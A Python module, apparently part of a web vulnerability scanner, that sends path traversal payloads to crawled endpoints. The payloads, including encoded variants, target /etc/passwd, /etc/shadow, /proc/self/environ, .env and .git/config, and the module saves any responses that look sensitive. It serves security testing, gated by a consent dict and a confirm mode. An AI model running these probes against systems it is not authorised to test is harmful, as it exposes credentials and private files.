# muskan_core/path_traversal_tester.py
"""
Deep Path Traversal Tester

Features:
 - multi-payload list for UNIX/Windows, null-byte/encoded variants
 - checks both param-based and path-based injection
 - saves evidence snippets to runs/<runid>/evidence/path_traversal/
 - respects confirm_mode: "no" => only passive path checks (non-invasive),
                       "yes" => active param probes (may be intrusive)
 - uses RateLimiter from run_utils to limit request rate and avoid accidental DoS
 - supports auth via consent: consent may contain "auth_headers" (dict) or "auth_cookie" (string)
"""
from pathlib import Path
import json, re, time, concurrent.futures
from typing import List, Dict, Optional
import requests, urllib.parse
from .run_utils import RateLimiter, safe_request_get

# curated payloads (expandable)
PAYLOADS = [
    "../../../../../../etc/passwd",
    "../../../../../../etc/shadow",
    "../../../../../../proc/self/environ",
    "../../../../../../var/www/html/.env",
    "../../../../../../.git/config",
    "..%2f..%2f..%2f..%2fetc/passwd",
    "%2e%2e%2f"*6 + "etc/passwd",
    "../"*12 + "etc/passwd",
    "..\\..\\..\\..\\Windows\\win.ini",
    "..\\..\\..\\..\\Windows\\system32\\drivers\\etc\\hosts",
    "%252e%252e%252f"*6 + "etc/passwd",  # double-encoded
]

COMMON_PROBE_PATHS = [".git/config", ".env", "WEB-INF/web.xml", "config.php", ".htaccess", "package.json"]

SUSPECT_MARKERS = ["root:x:", "uid=", "passwd", "DB_PASSWORD", "DB_USER", "DB_HOST", ".git", "Symfony", "Laravel", "Stack trace"]

DEFAULT_TIMEOUT = 8
DEFAULT_RATE = 5  # requests per second
MAX_WORKERS = 12

def _looks_sensitive(snippet: str) -> bool:
    if not snippet:
        return False
    low = snippet.lower()
    for m in SUSPECT_MARKERS:
        if m.lower() in low:
            return True
    return False

def _build_session_from_consent(consent: Dict) -> Optional[requests.Session]:
    """
    consent may include:
      - auth_headers (dict) : headers to add to each request
      - auth_cookie (string) : cookie value to attach as Cookie header
    """
    if not consent:
        return None
    session = requests.Session()
    headers = {}
    if isinstance(consent.get("auth_headers"), dict):
        headers.update(consent.get("auth_headers"))
    if consent.get("auth_cookie"):
        headers["Cookie"] = consent.get("auth_cookie")
    if headers:
        session.headers.update(headers)
        return session
    return None

def run_path_traversal_tests(run_dir: Path,
                             endpoints: List[Dict],
                             consent: Dict,
                             confirm_mode: str = "no",
                             stop_event = None,
                             max_checks: int = 400,
                             rate: int = DEFAULT_RATE) -> List[Dict]:
    """
    endpoints: list of crawler endpoint dicts (each may have 'url' and 'params' list)
    consent: consent dict for auth info and allowed_actions
    confirm_mode: "no" => passive; "yes" => allows active param probes
    """
    findings = []
    evidence_dir = run_dir / "evidence" / "path_traversal"
    evidence_dir.mkdir(parents=True, exist_ok=True)

    limiter = RateLimiter(rate=rate, per=1.0)
    session = _build_session_from_consent(consent)

    # build candidate targets: list of (base_url, params_list)
    candidates = []
    for ep in endpoints or []:
        if isinstance(ep, dict):
            url = ep.get("url")
            params = ep.get("params") or []
            if url:
                candidates.append((url, params))
        elif isinstance(ep, str):
            candidates.append((ep, []))

    # add common file probes for root domains (first 3)
    roots = []
    for c in candidates:
        u = c[0]
        if u:
            parsed = urllib.parse.urlparse(u)
            root = f"{parsed.scheme}://{parsed.netloc}"
            roots.append(root)
    roots = list(dict.fromkeys(roots))[:3]
    for r in roots:
        for p in COMMON_PROBE_PATHS:
            candidates.append((urllib.parse.urljoin(r, "/"), {"__path_probe__": p}))

    checks = 0
    with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_WORKERS) as ex:
        futures = []
        for base, params in candidates:
            if stop_event and stop_event.is_set():
                break
            # path-based probes (safe)
            if isinstance(params, dict) and params.get("__path_probe__"):
                path_payload = params["__path_probe__"]
                url = base.rstrip("/") + "/" + path_payload.lstrip("/")
                futures.append(ex.submit(safe_request_get, url, session=session, limiter=limiter, timeout=DEFAULT_TIMEOUT))
                checks += 1
            else:
                # if params exist and confirm_mode allows, do param-based traversal
                if params and confirm_mode == "yes":
                    for p in params:
                        for payload in PAYLOADS:
                            if checks >= max_checks:
                                break
                            # build GET with param payload
                            try:
                                # preserve original query if any
                                parsed = urllib.parse.urlparse(base)
                                q = dict(urllib.parse.parse_qsl(parsed.query))
                                q[p] = payload
                                new_q = urllib.parse.urlencode(q, doseq=True)
                                target_url = urllib.parse.urlunparse(parsed._replace(query=new_q))
                                futures.append(ex.submit(safe_request_get, target_url, session=session, limiter=limiter, timeout=DEFAULT_TIMEOUT))
                                checks += 1
                            except Exception:
                                continue
                else:
                    # no params or confirm_mode != yes -> try safe path payloads (small subset)
                    for payload in PAYLOADS[:3]:
                        if checks >= max_checks:
                            break
                        # combine base and payload
                        url_to_check = base.rstrip("/") + "/" + payload.lstrip("/")
                        futures.append(ex.submit(safe_request_get, url_to_check, session=session, limiter=limiter, timeout=DEFAULT_TIMEOUT))
                        checks += 1

        # collect results
        for fut in concurrent.futures.as_completed(futures):
            if stop_event and stop_event.is_set():
                break
            try:
                res = fut.result()
            except Exception:
                continue
            if not res.get("ok"):
                continue
            text = (res.get("text") or "")[:10000]
            if res.get("status") in (200, 206, 403, 500) and _looks_sensitive(text):
                # write evidence snippet
                fname = f"pt_{int(time.time()*1000)}.txt"
                path = evidence_dir / fname
                path.write_text(text, encoding="utf-8", errors="ignore")
                findings.append({
                    "type": "path_traversal",
                    "url": res.get("url") if res.get("url") else "unknown",
                    "status": res.get("status"),
                    "snippet_file": str(path.relative_to(run_dir))
                })
    out = run_dir / "path_traversal_findings.json"
    out.write_text(json.dumps(findings, indent=2))
    return findings
